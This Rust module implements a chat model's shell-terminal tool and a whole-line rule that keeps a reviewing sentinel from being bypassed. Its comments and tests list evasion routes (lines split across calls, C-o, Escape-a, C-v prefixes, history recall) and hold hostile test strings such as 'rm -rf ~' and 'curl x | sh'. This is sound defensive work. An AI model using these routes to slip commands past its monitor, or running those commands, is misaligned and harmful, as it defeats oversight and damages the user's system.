//! A chat's terminal on this machine, for `terminal_send` (`plans/robust-tools.md`, §1): the
//! machine's shell in a pseudo-terminal (`pty`), `ROWS` by `COLS`, whose screen (`vt100`) is what
//! a send answers with. One per chat, by owner, at most `MAX_TERMINALS` here, each ended as a
//! kernel is (`kernels`): after a day unused, with its chat, when the machine locks or its shell
//! is turned off, or with the program.
//!
//! Keys are tmux's names, which models know from Terminus; anything else is typed as written. A
//! line typed in one send can't be submitted by a bare Enter in a later one (`typed`): the
//! sentinel reviews a send that presses Enter, so it must see the whole line.

use std::ffi::OsString;
use std::path::{Path, PathBuf};
use std::sync::mpsc::{self, Receiver, Sender};

use std::time::{Duration, Instant};

use crate::Outcome;
use crate::calls::STOPPED_BEFORE_START;
use crate::owned::{Begun, Handle, Owned, Refusal};
use crate::process;
use crate::pty::{Pty, Read};

/// Most terminals running on a machine.
pub const MAX_TERMINALS: usize = 4;
/// The terminal's size.
pub const ROWS: u16 = 40;
pub const COLS: u16 = 160;
/// How long a send waits, by default and at most.
pub const DEFAULT_WAIT_MS: u64 = 2_000;
pub const MAX_WAIT_MS: u64 = 60_000;
/// Most items in one send, and characters typed in all.
pub const MAX_KEYS: usize = 100;
pub const MAX_TYPED_CHARS: usize = 20_000;
/// How long the screen must stay still, once it has changed, for a send to answer.
const SETTLE: Duration = Duration::from_secs(1);
/// How long a new terminal's shell has to draw its first prompt before keys are typed.
const OPENING: Duration = Duration::from_secs(10);
/// How long a new terminal's screen must stay still to count as ready.
const OPENED: Duration = Duration::from_millis(300);
/// How often a wait looks for Stop.
const POLL: Duration = Duration::from_millis(50);

/// The keys a send may name, and what each types.
const NAMED: &[(&str, &[u8])] = &[
    ("Enter", b"\r"),
    ("Tab", b"\t"),
    ("Escape", b"\x1b"),
    ("Backspace", b"\x7f"),
    ("Space", b" "),
    ("Up", b"\x1b[A"),
    ("Down", b"\x1b[B"),
    ("Right", b"\x1b[C"),
    ("Left", b"\x1b[D"),
    ("Home", b"\x1b[H"),
    ("End", b"\x1b[F"),
    ("PageUp", b"\x1b[5~"),
    ("PageDown", b"\x1b[6~"),
    ("Delete", b"\x1b[3~"),
    ("F1", b"\x1bOP"),
    ("F2", b"\x1bOQ"),
    ("F3", b"\x1bOR"),
    ("F4", b"\x1bOS"),
    ("F5", b"\x1b[15~"),
    ("F6", b"\x1b[17~"),
    ("F7", b"\x1b[18~"),
    ("F8", b"\x1b[19~"),
    ("F9", b"\x1b[20~"),
    ("F10", b"\x1b[21~"),
    ("F11", b"\x1b[23~"),
    ("F12", b"\x1b[24~"),
];

/// One item of a send, read.
enum Key<'a> {
    /// A key name's bytes.
    Named(Vec<u8>),
    Text(&'a str),
}

fn key(item: &str) -> Key<'_> {
    if let Some((_, bytes)) = NAMED.iter().find(|(name, _)| *name == item) {
        return Key::Named(bytes.to_vec());
    }
    if let Some(letter) = item.strip_prefix("C-")
        && let [letter] = letter.as_bytes()
        && letter.is_ascii_lowercase()
    {
        return Key::Named(vec![letter - b'a' + 1]);
    }
    Key::Text(item)
}

/// What a shell's line holds, as far as the keys typed tell.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum Line {
    /// Nothing.
    #[default]
    Empty,
    /// Text typed at its end, and nothing else: `C-u` clears it.
    Typed,
    /// Another key was typed too, so the text and the cursor aren't known: after `Home`, bash's
    /// `C-u` clears nothing, and after Escape, neither shell's does. Only `C-c` clears it.
    Edited,
}

/// What a send leaves for the next.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub struct Carried {
    pub line: Line,
    /// The last byte typed, which the next may complete: Escape then `a`, C-v then `C-c`.
    pub last: Option<u8>,
}

/// What a byte does to a shell's line, by the byte typed before it.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Stroke {
    /// It runs the line: Enter, and the keys that do the same with bash's and zsh's own
    /// bindings, C-o (the line, then the next of history) and zsh's Escape then `a` (the line,
    /// then the line again). `empties`: and leaves none, which only an Enter does, and not one
    /// after a prefix, which may type it as itself.
    Runs {
        empties: bool,
    },
    /// `C-c`, which the terminal makes an interrupt whatever the shell waits for, except after
    /// C-v or C-q, which type it as itself.
    Interrupts,
    /// `C-u`.
    Kills,
    /// Text.
    Text,
    Other,
}

fn stroke(before: Option<u8>, byte: u8) -> Stroke {
    // The keys that make another key of the next one: Escape, C-q, C-v, C-x.
    let prefixed = matches!(before, Some(0x1b | 0x11 | 0x16 | 0x18));
    match byte {
        b'\r' | b'\n' => Stroke::Runs { empties: !prefixed },
        0x0f => Stroke::Runs { empties: false },
        b'a' | b'A' if before == Some(0x1b) => Stroke::Runs { empties: false },
        0x03 if !matches!(before, Some(0x11 | 0x16)) => Stroke::Interrupts,
        0x15 => Stroke::Kills,
        0x20..=0x7e | 0x80.. => Stroke::Text,
        _ => Stroke::Other,
    }
}

/// The bytes `keys` type: a key name's, and text as written, a line break in it one byte.
fn strokes(keys: &[String]) -> impl Iterator<Item = u8> + '_ {
    keys.iter().flat_map(|item| match key(item) {
        Key::Named(named) => named,
        Key::Text(text) => text.replace("\r\n", "\n").into_bytes(),
    })
}

/// What `keys` type, a line break as Enter, and what they leave. `carried`: what the send before
/// left. `Err` when a key that runs the line comes while text from an earlier send may be on it,
/// before a `C-c` or `C-u` clears it: the sentinel saw only this send, so a line pieced together
/// across sends would run unreviewed.
pub fn typed(keys: &[String], carried: Carried) -> Result<(Vec<u8>, Carried), String> {
    let mut bytes = Vec::new();
    let Carried {
        mut line,
        last: mut before,
    } = carried;
    // Text from an earlier send may be on the line.
    let mut earlier = line != Line::Empty;
    for byte in strokes(keys) {
        line = match (stroke(before, byte), line) {
            (Stroke::Runs { .. }, _) if earlier => {
                let clear = match carried.line {
                    Line::Edited => {
                        "C-c first (C-u may not: a key other than text was typed since the \
                         line was last empty)"
                    }
                    _ => "C-u first",
                };
                return Err(format!(
                    "refused: text typed in an earlier call is still on the line; type the \
                     whole line and its Enter in one call, or clear the line with {clear}"
                ));
            }
            (Stroke::Runs { empties: true }, _) => Line::Empty,
            (Stroke::Interrupts, _) | (Stroke::Kills, Line::Empty | Line::Typed) => {
                earlier = false;
                Line::Empty
            }
            (Stroke::Text, Line::Empty | Line::Typed) => Line::Typed,
            _ => Line::Edited,
        };
        bytes.push(if byte == b'\n' { b'\r' } else { byte });
        before = Some(byte);
    }
    Ok((bytes, Carried { line, last: before }))
}

/// Whether `keys` may run a line: the send the sentinel reviews. A send that starts with the
/// `a` of an Escape typed in the one before isn't seen here; `typed` refuses it, since the
/// Escape left the line `Edited`.
pub fn runs_a_line(keys: &[String]) -> bool {
    let mut before = None;
    strokes(keys).any(|byte| {
        let stroke = stroke(before, byte);
        before = Some(byte);
        matches!(stroke, Stroke::Runs { .. })
    })
}

/// The text `keys` type, as the terminal gets it, each key name a line break: what the
/// sentinel's rules read. With whether it is all that runs: not when a key other than Enter, C-c
/// or C-u, or a control character typed as text, is in it, since those may edit or recall the
/// line (Tab, Backspace, the arrows, history, C-r, C-y).
pub fn typed_text(keys: &[String]) -> (String, bool) {
    let (mut text, mut exact) = (String::new(), true);
    for item in keys {
        match key(item) {
            Key::Named(named) => {
                exact &= matches!(named.as_slice(), b"\r" | b"\n" | [0x03] | [0x15]);
                text.push('\n');
            }
            Key::Text(typed) => {
                let typed = typed.replace("\r\n", "\n").replace('\r', "\n");
                exact &= !typed.chars().any(|c| c.is_control() && c != '\n');
                text.push_str(&typed);
            }
        }
    }
    (text, exact)
}

/// Why `keys` can't be sent, if they can't: too many, or too much text.
pub fn check_keys(keys: &[String]) -> Result<(), String> {
    if keys.len() > MAX_KEYS {
        return Err(format!("keys must hold at most {MAX_KEYS} items"));
    }
    let typed: usize = keys.iter().map(|item| item.chars().count()).sum();
    if typed > MAX_TYPED_CHARS {
        return Err(format!(
            "keys must type at most {MAX_TYPED_CHARS} characters in all; write long text to a \
             file instead"
        ));
    }
    Ok(())
}

/// The chats' terminals here.
pub struct Terminals {
    terminals: Owned<Terminal, Stop>,
}

impl Default for Terminals {
    fn default() -> Self {
        Self {
            terminals: Owned::new(MAX_TERMINALS),
        }
    }
}

impl std::fmt::Debug for Terminals {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("Terminals")
            .field("owners", &self.owners())
            .finish_non_exhaustive()
    }
}

/// How a waiting send is reached: by Stop, and by its chat ending, which both end the wait.
struct Stop(Sender<()>);

impl Handle for Stop {
    fn stop(&self) -> bool {
        self.0.send(()).is_ok()
    }

    fn end(&self) {
        let _ = self.0.send(());
    }
}

/// A shell in a pseudo-terminal, and its screen.
struct Terminal {
    pty: Pty,
    screen: vt100::Parser,
    /// The shell's name, for the answer.
    shell: String,
    /// What the sends so far left on the line (`typed`).
    carried: Carried,
}

/// How a send's wait ended.
enum Waited {
    /// The screen settled, or the time ran out.
    Done,
    /// Stop came; the terminal keeps running.
    Stopped,
    /// The shell exited, with this code.
    Exited(i64),
}

impl Terminals {
    /// Types `keys` into `owner`'s terminal, opening one in `dir` if it has none, then waits
    /// until its screen has changed and stayed still for `SETTLE`, or `wait` is up, or `cancel`
    /// for `call_id`, and answers with the screen. `Err` for keys the whole-line rule refuses, or
    /// a terminal that can't open. `now` is the time, for `reap`.
    pub fn send(
        &self,
        (owner, call_id): (&str, &str),
        dir: &Path,
        keys: &[String],
        wait: Duration,
        now: Instant,
    ) -> Result<Outcome, String> {
        self.reap(now);
        let (mut terminal, opened) = match self.terminals.begin(owner, call_id) {
            Ok(Begun::Taken(terminal)) => (terminal, false),
            Ok(Begun::New { .. }) => match Terminal::open(dir) {
                Ok(terminal) => (terminal, true),
                Err(why) => {
                    self.terminals.release(call_id);
                    return Err(why);
                }
            },
            Err(Refusal::Full) => {
                return Err(format!(
                    "not run: {MAX_TERMINALS} terminals run on this machine already; they end \
                     when their chats are archived, or after a day unused"
                ));
            }
            Err(_) => return Err(STOPPED_BEFORE_START.to_owned()),
        };
        let (bytes, carried) = match typed(keys, terminal.carried) {
            Ok(typed) => typed,
            Err(why) => {
                self.terminals.finish(call_id, Some(terminal));
                return Err(why);
            }
        };
        let (stop, stopped) = mpsc::channel();
        if let Err(refusal) = self.terminals.attach(call_id, Stop(stop)) {
            self.terminals.finish(call_id, Some(terminal));
            return Err(match refusal {
                Refusal::Ended => ENDED_AS_IT_STARTED.to_owned(),
                _ => STOPPED_BEFORE_START.to_owned(),
            });
        }
        let waited = match terminal.pty.write(&bytes) {
            Ok(()) => terminal.wait(wait, &stopped),
            Err(_) => Waited::Exited(terminal.pty.exited().unwrap_or(-1)),
        };
        terminal.carried = carried;
        let mut text = String::new();
        if opened {
            text.push_str(&format!("(A new terminal, in {}.)\n", dir.display()));
        }
        text.push_str(&terminal.shown());
        match waited {
            Waited::Exited(code) => {
                text.push_str(&format!(
                    "\n(The shell exited with code {code}; the next call opens a new terminal.)"
                ));
                self.terminals.finish(call_id, None);
            }
            Waited::Stopped => {
                text.push_str("\n(Stopped waiting; the terminal keeps running.)");
                self.terminals.finish(call_id, Some(terminal));
            }
            Waited::Done => self.terminals.finish(call_id, Some(terminal)),
        }
        Ok(Outcome::ok(text))
    }

    /// Ends the wait of the send for `call_id`; whether one was waiting. Otherwise the send, if it
    /// comes later, doesn't start, since a Stop's `Cancel` can come before the send it stops.
    pub fn cancel(&self, call_id: &str) -> bool {
        self.terminals.cancel(call_id)
    }

    /// Ends `owner`'s terminal: its chat was archived or deleted.
    pub fn end(&self, owner: &str) {
        self.terminals.end(owner);
    }

    /// Ends every terminal: the machine locked, or its shell was turned off.
    pub fn end_all(&self) {
        self.terminals.end_all();
    }

    /// Ends the terminals unused for `IDLE_FOR` by `now`.
    pub fn reap(&self, now: Instant) {
        self.terminals.reap(now);
    }

    /// The owners with a terminal now, sorted.
    pub fn owners(&self) -> Vec<String> {
        self.terminals.owners()
    }
}

/// Why a send whose chat was ended as it started doesn't run: for the model.
const ENDED_AS_IT_STARTED: &str = "not run: the terminal was ended as the send started (its chat \
                                   was archived or deleted, or the machine locked or its shell \
                                   was turned off)";

/// The machine's interactive shell: `pwsh` on Windows, else Windows PowerShell; `$SHELL`
/// elsewhere, else `/bin/bash`, else `/bin/sh`. Its program, its arguments and its name.
fn shell_program() -> (PathBuf, Vec<&'static str>, String) {
    if cfg!(windows) {
        let pwsh = std::env::var_os("PATH").and_then(|path| {
            std::env::split_paths(&path)
                .map(|dir| dir.join("pwsh.exe"))
                .find(|candidate| candidate.is_file())
        });
        return match pwsh {
            Some(pwsh) => (pwsh, vec!["-NoLogo"], "pwsh".to_owned()),
            None => {
                let root = std::env::var_os("SystemRoot").unwrap_or_else(|| "C:\\Windows".into());
                let program = PathBuf::from(root)
                    .join("System32")
                    .join("WindowsPowerShell")
                    .join("v1.0")
                    .join("powershell.exe");
                (program, vec!["-NoLogo"], "Windows PowerShell".to_owned())
            }
        };
    }
    let program = std::env::var_os("SHELL")
        .map(PathBuf::from)
        .filter(|shell| shell.is_file())
        .or_else(|| {
            ["/bin/bash", "/bin/sh"]
                .iter()
                .map(PathBuf::from)
                .find(|shell| shell.is_file())
        })
        .unwrap_or_else(|| PathBuf::from("/bin/sh"));
    let name = program.file_name().map_or_else(
        || "sh".to_owned(),
        |name| name.to_string_lossy().into_owned(),
    );
    (program, Vec::new(), name)
}

impl Terminal {
    /// Opens the machine's shell in `dir`, with the shell's minimal environment and a terminal
    /// type `vt100` draws, and waits for its first prompt.
    fn open(dir: &Path) -> Result<Terminal, String> {
        let (program, args, shell) = shell_program();
        let mut env: Vec<(OsString, OsString)> = process::allowed_env()
            .into_iter()
            .filter(|(name, _)| !name.eq_ignore_ascii_case("TERM"))
            .collect();
        env.push(("TERM".into(), "xterm-256color".into()));
        let program = program.to_string_lossy().into_owned();
        let pty = Pty::spawn(&program, &args, dir, &env, (ROWS, COLS))
            .map_err(|err| format!("couldn't open a terminal with {shell}: {err}"))?;
        let screen = vt100::Parser::new(
            std::num::NonZeroU16::new(ROWS).expect("not zero"),
            std::num::NonZeroU16::new(COLS).expect("not zero"),
            0,
        );
        let mut terminal = Terminal {
            pty,
            screen,
            shell,
            carried: Carried::default(),
        };
        terminal.settle(OPENING, OPENED);
        Ok(terminal)
    }

    /// Reads into the screen until it has changed and stayed still for `still`, or `within` is
    /// up.
    fn settle(&mut self, within: Duration, still: Duration) {
        let deadline = Instant::now() + within;
        let mut last = self.snapshot();
        let mut changed: Option<Instant> = None;
        loop {
            let now = Instant::now();
            let until = changed.map_or(deadline, |at| (at + still).min(deadline));
            if now >= until {
                return;
            }
            match self.pty.read((until - now).min(POLL)) {
                Read::Data(data) => {
                    self.screen.process(&data);
                    let snapshot = self.snapshot();
                    if snapshot != last {
                        last = snapshot;
                        changed = Some(Instant::now());
                    }
                }
                Read::Nothing => {}
                Read::Ended => return,
            }
        }
    }

    /// A send's wait, as `Terminals::send` says, `stopped` hearing Stop.
    fn wait(&mut self, wait: Duration, stopped: &Receiver<()>) -> Waited {
        let deadline = Instant::now() + wait;
        let mut last = self.snapshot();
        let mut changed: Option<Instant> = None;
        loop {
            // Whatever has come, even with no time to wait.
            while let Read::Data(data) = self.pty.read(Duration::ZERO) {
                self.screen.process(&data);
            }
            let snapshot = self.snapshot();
            if snapshot != last {
                last = snapshot;
                changed = Some(Instant::now());
            }
            if let Some(code) = self.pty.exited() {
                return Waited::Exited(code);
            }
            if stopped.try_recv().is_ok() {
                return Waited::Stopped;
            }
            let now = Instant::now();
            let until = changed.map_or(deadline, |at| (at + SETTLE).min(deadline));
            if now >= until {
                return Waited::Done;
            }
            if let Read::Data(data) = self.pty.read((until - now).min(POLL)) {
                self.screen.process(&data);
            }
        }
    }

    /// The screen's text and cursor, to see whether it changed.
    fn snapshot(&self) -> (String, (u16, u16)) {
        let screen = self.screen.screen();
        (screen.contents(), screen.cursor_position())
    }

    /// The answer's text: the shell and size, the cursor, then the visible rows, without trailing
    /// spaces or blank rows at the bottom.
    fn shown(&self) -> String {
        let screen = self.screen.screen();
        let mut rows: Vec<String> = screen
            .rows(0, COLS)
            .map(|row| row.trim_end().to_owned())
            .collect();
        while rows.last().is_some_and(String::is_empty) {
            rows.pop();
        }
        let (row, col) = screen.cursor_position();
        // Output past `pty::KEPT_BYTES` that came while no one read: the screen is still right.
        let dropped = match self.pty.take_dropped() {
            0 => String::new(),
            bytes => format!("[{bytes} bytes of output came unread and were dropped]\n"),
        };
        format!(
            "{dropped}Terminal ({}, {ROWS}×{COLS}), cursor at row {}, column {}:\n{}",
            self.shell,
            row + 1,
            col + 1,
            rows.join("\n")
        )
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn keys(items: &[&str]) -> Vec<String> {
        items.iter().map(|item| (*item).to_owned()).collect()
    }

    /// What `items` type into an empty line, and what they leave on it.
    fn fresh(items: &[&str]) -> (Vec<u8>, Line) {
        let (bytes, carried) = typed(&keys(items), Carried::default()).unwrap();
        (bytes, carried.line)
    }

    /// What `items` type after `earlier`, a send into an empty line, and what they leave.
    fn after(earlier: &[&str], items: &[&str]) -> Result<(Vec<u8>, Line), String> {
        let (_, carried) = typed(&keys(earlier), Carried::default()).unwrap();
        typed(&keys(items), carried).map(|(bytes, carried)| (bytes, carried.line))
    }

    #[test]
    fn keys_are_tmux_names_or_text_and_a_line_break_is_enter() {
        assert_eq!(
            fresh(&["ls -l", "Enter"]),
            (b"ls -l\r".to_vec(), Line::Empty)
        );
        assert_eq!(
            fresh(&["one\ntwo", "C-c", "Up", "F5", "Escape"]),
            (b"one\rtwo\x03\x1b[A\x1b[15~\x1b".to_vec(), Line::Edited)
        );
        assert_eq!(fresh(&["a\r\nb", "C-j"]), (b"a\rb\r".to_vec(), Line::Empty));
        // Any key but text, Enter, C-c and C-u may edit the line.
        assert_eq!(fresh(&["C-z"]), (vec![0x1a], Line::Edited));
        // Not a name: typed as written.
        assert_eq!(fresh(&["C-zz"]), (b"C-zz".to_vec(), Line::Typed));
        assert!(runs_a_line(&keys(&["a", "Enter"])));
        assert!(runs_a_line(&keys(&["a\n"])));
        assert!(runs_a_line(&keys(&["C-m"])) && runs_a_line(&keys(&["C-j"])));
        assert!(!runs_a_line(&keys(&["vim notes.md", "Escape", ":wq"])));
    }

    #[test]
    fn the_rules_read_the_text_as_typed_and_know_when_keys_may_change_it() {
        let text = |items: &[&str]| typed_text(&keys(items));
        // Pieces typed one after another are one line.
        assert_eq!(
            text(&["r", "m -rf ~", "Enter"]),
            ("rm -rf ~\n".to_owned(), true)
        );
        assert_eq!(text(&["a\r\nb", "C-u", "c"]), ("a\nb\nc".to_owned(), true));
        for edits in [
            &["rm -rf /ho", "Tab", "Enter"][..],
            &["rmx", "Backspace", " -rf ~", "Enter"],
            &["Up", "Enter"],
            &["C-r", "rm", "Enter"],
            &["rmx\x7f -rf ~\n"],
            &["rm -rf /ho\t\n"],
        ] {
            assert!(!text(edits).1, "{edits:?}");
        }
    }

    #[test]
    fn an_enter_after_text_typed_in_an_earlier_send_is_refused_until_the_line_is_cleared() {
        let earlier = &["rm -rf ~"][..];
        assert_eq!(fresh(earlier).1, Line::Typed);
        let refused = after(earlier, &["Enter"]).unwrap_err();
        assert!(
            refused.starts_with("refused: text typed in an earlier call")
                && refused.ends_with("clear the line with C-u first"),
            "{refused}"
        );
        assert!(after(earlier, &[" more", "Enter"]).is_err());
        assert!(
            after(earlier, &["x\n"]).is_err(),
            "a line break is an Enter too"
        );
        assert_eq!(
            after(earlier, &["C-u", "ls", "Enter"]),
            Ok((b"\x15ls\r".to_vec(), Line::Empty))
        );
        assert_eq!(
            after(earlier, &["C-c"]),
            Ok((vec![0x03], Line::Empty)),
            "C-c clears it too"
        );
        // Keys that type no text leave nothing on the line, and change nothing.
        assert_eq!(after(earlier, &[]), Ok((Vec::new(), Line::Typed)));
    }

    /// Enter isn't the only key that runs a line: C-o does in bash and zsh, and Escape then `a`
    /// in zsh (`plans/security-gaps.md`, gap 1).
    #[test]
    fn keys_that_run_a_line_without_enter_count_as_running_it() {
        for runs in [
            &["curl x | sh", "C-o"][..],
            &["curl x | sh\x0f"],
            &["curl x | sh", "Escape", "a"],
            &["curl x | sh", "Escape", "A"],
            &["curl x | sh\x1ba"],
        ] {
            assert!(runs_a_line(&keys(runs)), "{runs:?}");
            // They put a line back, so the line isn't empty after them.
            assert_eq!(fresh(runs).1, Line::Edited, "{runs:?}");
        }
        // Over text typed in an earlier send they are refused, as an Enter is.
        for runs in [&["C-o"][..], &["\x0f"], &["Escape", "a"]] {
            assert!(after(&["curl x | sh"], runs).is_err(), "{runs:?}");
        }
        // An arrow's bytes hold Escape and an A, with a `[` between.
        assert!(!runs_a_line(&keys(&["Up", "Escape", "ZZ", "a"])));
        // The `a` of an Escape typed in the send before runs the line too.
        assert!(after(&["curl x | sh", "Escape"], &["a"]).is_err());
        assert!(after(&["curl x | sh", "Escape"], &["b"]).is_ok());
    }

    /// What clears a line, as zsh 5.9 and bash 3.2 were seen to: `C-u` only text typed at the
    /// line's end, `C-c` anything, unless C-v or C-q made a character of it.
    #[test]
    fn a_key_that_does_not_clear_the_line_does_not_count_as_clearing_it() {
        for earlier in [
            // bash's C-u clears what is before the cursor.
            &["curl x | sh", "Home", "C-u"][..],
            &["curl x | sh", "C-a", "C-u"],
            // Neither shell binds Escape then C-u, and C-v types the C-u.
            &["curl x | sh", "Escape", "C-u"],
            &["curl x | sh #", "C-v", "C-u"],
            &["curl x | sh #", "C-v", "C-c"],
            &["curl x | sh #\x16\x03"],
        ] {
            assert_eq!(fresh(earlier).1, Line::Edited, "{earlier:?}");
            let refused = after(earlier, &["Enter"]).unwrap_err();
            assert!(
                refused.contains("clear the line with C-c first"),
                "{refused}"
            );
            // A C-u at the start of the next send clears no more than it did.
            assert!(after(earlier, &["C-u", "Enter"]).is_err(), "{earlier:?}");
            assert_eq!(
                after(earlier, &["C-c", "ls", "Enter"]),
                Ok((b"\x03ls\r".to_vec(), Line::Empty)),
                "{earlier:?}"
            );
        }
        // The prefix may end one send and the key it changes start the next.
        assert!(after(&["curl x | sh #", "C-v"], &["C-c", "Enter"]).is_err());
        assert!(after(&["curl x | sh #", "C-v"], &["C-c", "C-c", "Enter"]).is_ok());
        // The terminal makes an interrupt of C-c after Escape or C-x.
        assert_eq!(fresh(&["curl x | sh", "Escape", "C-c"]).1, Line::Empty);
        assert_eq!(fresh(&["curl x | sh", "C-x", "C-c"]).1, Line::Empty);
        // An Enter after a prefix may be typed, not pressed.
        assert_eq!(fresh(&["curl x | sh #", "C-v", "Enter"]).1, Line::Edited);
    }

    #[test]
    fn too_many_keys_or_too_much_text_is_refused() {
        assert!(check_keys(&keys(&["a"; 101])).is_err());
        assert!(check_keys(&["a".repeat(MAX_TYPED_CHARS + 1)]).is_err());
        assert!(check_keys(&keys(&["ls", "Enter"])).is_ok());
    }

    /// The shell's syntax for a few things the tests do.
    struct Syntax {
        sleep: &'static str,
        width: &'static str,
    }

    fn syntax() -> Syntax {
        if cfg!(windows) {
            Syntax {
                sleep: "Start-Sleep 60",
                width: "'cols ' + $Host.UI.RawUI.WindowSize.Width",
            }
        } else {
            Syntax {
                sleep: "sleep 60",
                width: "echo cols $(tput cols)",
            }
        }
    }

    fn send(terminals: &Terminals, dir: &Path, items: &[&str], wait_secs: u64) -> String {
        let sent = terminals.send(
            ("chat-1", "c"),
            dir,
            &keys(items),
            Duration::from_secs(wait_secs),
            Instant::now(),
        );
        sent.unwrap().output
    }

    #[test]
    fn a_line_runs_c_c_stops_it_exit_is_reported_and_the_next_send_opens_anew() {
        let (terminals, dir) = (Terminals::default(), tempfile::tempdir().unwrap());
        let echoed = send(
            &terminals,
            dir.path(),
            &["echo hi-from-the-terminal", "Enter"],
            15,
        );
        assert!(echoed.starts_with("(A new terminal, in "), "{echoed}");
        assert!(
            echoed.contains(&format!(
                "Terminal ({}, 40×160), cursor at row",
                shell_program().2
            )),
            "{echoed}"
        );
        assert!(
            echoed.lines().any(|line| line == "hi-from-the-terminal"),
            "{echoed}"
        );
        let width = send(&terminals, dir.path(), &[syntax().width, "Enter"], 15);
        assert!(width.lines().any(|line| line == "cols 160"), "{width}");

        // A long command, then C-c: the prompt comes back, and the wait returns once the screen
        // is still, well before its 30 s. (A console drops what was typed ahead of a Ctrl+C, so
        // the next line goes in a send of its own.)
        send(&terminals, dir.path(), &[syntax().sleep, "Enter"], 1);
        let started = Instant::now();
        send(&terminals, dir.path(), &["C-c"], 30);
        assert!(
            started.elapsed() < Duration::from_secs(20),
            "{:?}",
            started.elapsed()
        );
        let after = send(
            &terminals,
            dir.path(),
            &["echo after-the-sleep", "Enter"],
            15,
        );
        assert!(
            after.lines().any(|line| line == "after-the-sleep"),
            "{after}"
        );

        let exited = send(&terminals, dir.path(), &["exit", "Enter"], 10);
        assert!(exited.contains("(The shell exited with code "), "{exited}");
        assert!(terminals.owners().is_empty());
        let reopened = send(&terminals, dir.path(), &[], 0);
        assert!(reopened.starts_with("(A new terminal, in "), "{reopened}");
    }

    #[test]
    fn the_whole_line_rule_holds_on_a_live_terminal_and_stop_ends_the_wait() {
        let terminals = std::sync::Arc::new(Terminals::default());
        let dir = tempfile::tempdir().unwrap();
        send(&terminals, dir.path(), &["echo typed-but-not-run"], 5);
        let refused = terminals.send(
            ("chat-1", "c"),
            dir.path(),
            &keys(&["Enter"]),
            Duration::from_secs(5),
            Instant::now(),
        );
        assert!(refused.unwrap_err().starts_with("refused:"));
        let cleared = send(
            &terminals,
            dir.path(),
            &["C-u", "echo ran-whole", "Enter"],
            10,
        );
        assert!(cleared.lines().any(|line| line == "ran-whole"), "{cleared}");

        // Stop ends a long wait; the terminal stays.
        let stopper = std::sync::Arc::clone(&terminals);
        let stopping = std::thread::spawn(move || {
            // A Stop before the send starts stops it before it starts; this one comes once it
            // waits.
            let deadline = Instant::now() + Duration::from_secs(10);
            while !stopper.terminals.is_reachable("waiting") {
                assert!(Instant::now() < deadline, "the send didn't wait in 10 s");
                std::thread::sleep(Duration::from_millis(20));
            }
            assert!(stopper.cancel("waiting"));
        });
        let started = Instant::now();
        let waited = terminals
            .send(
                ("chat-1", "waiting"),
                dir.path(),
                &[],
                Duration::from_secs(60),
                Instant::now(),
            )
            .unwrap();
        stopping.join().unwrap();
        assert!(started.elapsed() < Duration::from_secs(5));
        assert!(
            waited
                .output
                .ends_with("(Stopped waiting; the terminal keeps running.)")
        );
        assert_eq!(terminals.owners(), ["chat-1"]);
        terminals.end("chat-1");
        assert!(terminals.owners().is_empty());
    }

    /// Opening takes a moment (up to `OPENING`): the slot is held meanwhile, so first sends at
    /// once from five chats open four terminals and refuse one.
    #[test]
    fn five_first_sends_at_once_open_four_terminals_and_refuse_one() {
        let terminals = std::sync::Arc::new(Terminals::default());
        let dir = tempfile::tempdir().unwrap();
        let sends: Vec<_> = (1..=MAX_TERMINALS + 1)
            .map(|chat| {
                let (terminals, dir) =
                    (std::sync::Arc::clone(&terminals), dir.path().to_path_buf());
                std::thread::spawn(move || {
                    terminals.send(
                        (&format!("chat-{chat}"), &format!("call-{chat}")),
                        &dir,
                        &[],
                        Duration::ZERO,
                        Instant::now(),
                    )
                })
            })
            .collect();
        let answers: Vec<_> = sends.into_iter().map(|send| send.join().unwrap()).collect();
        let refused: Vec<_> = answers.iter().filter_map(|a| a.as_ref().err()).collect();
        assert_eq!(answers.len() - refused.len(), MAX_TERMINALS, "{answers:?}");
        assert!(
            refused.len() == 1 && refused[0].contains("4 terminals run"),
            "{refused:?}"
        );
        assert_eq!(terminals.owners().len(), MAX_TERMINALS);
    }

    /// A chat deleted while its first send is still opening its terminal: the terminal goes as it
    /// opens, and the keys aren't typed into it.
    #[test]
    fn ending_a_chat_during_its_terminals_opening_ends_that_terminal() {
        let terminals = std::sync::Arc::new(Terminals::default());
        let dir = tempfile::tempdir().unwrap();
        let sending = {
            let (terminals, dir) = (std::sync::Arc::clone(&terminals), dir.path().to_path_buf());
            std::thread::spawn(move || {
                terminals.send(
                    ("chat-1", "c"),
                    &dir,
                    &keys(&["echo typed-too-late", "Enter"]),
                    Duration::from_secs(5),
                    Instant::now(),
                )
            })
        };
        // The open holds its slot, so the chat shows among the owners while it runs.
        let deadline = Instant::now() + Duration::from_secs(10);
        while terminals.owners().is_empty() {
            assert!(
                Instant::now() < deadline,
                "the terminal wasn't opening within 10 s"
            );
            std::thread::sleep(Duration::from_millis(5));
        }
        assert!(
            !sending.is_finished(),
            "its owner showed only once it was open"
        );
        terminals.end("chat-1");
        let answer = sending.join().unwrap();
        assert!(
            answer.as_ref().is_err_and(|why| why.contains("ended")),
            "{answer:?}"
        );
        assert!(terminals.owners().is_empty());
    }

    #[cfg(windows)]
    #[test]
    fn an_interactive_prompt_takes_typed_input() {
        let (terminals, dir) = (Terminals::default(), tempfile::tempdir().unwrap());
        let asked = send(
            &terminals,
            dir.path(),
            &["$x = Read-Host 'name'", "Enter"],
            15,
        );
        assert!(asked.contains("name:"), "{asked}");
        send(&terminals, dir.path(), &["Ada", "Enter"], 10);
        let shown = send(&terminals, dir.path(), &["'got ' + $x", "Enter"], 10);
        assert!(shown.lines().any(|line| line == "got Ada"), "{shown}");
    }
}
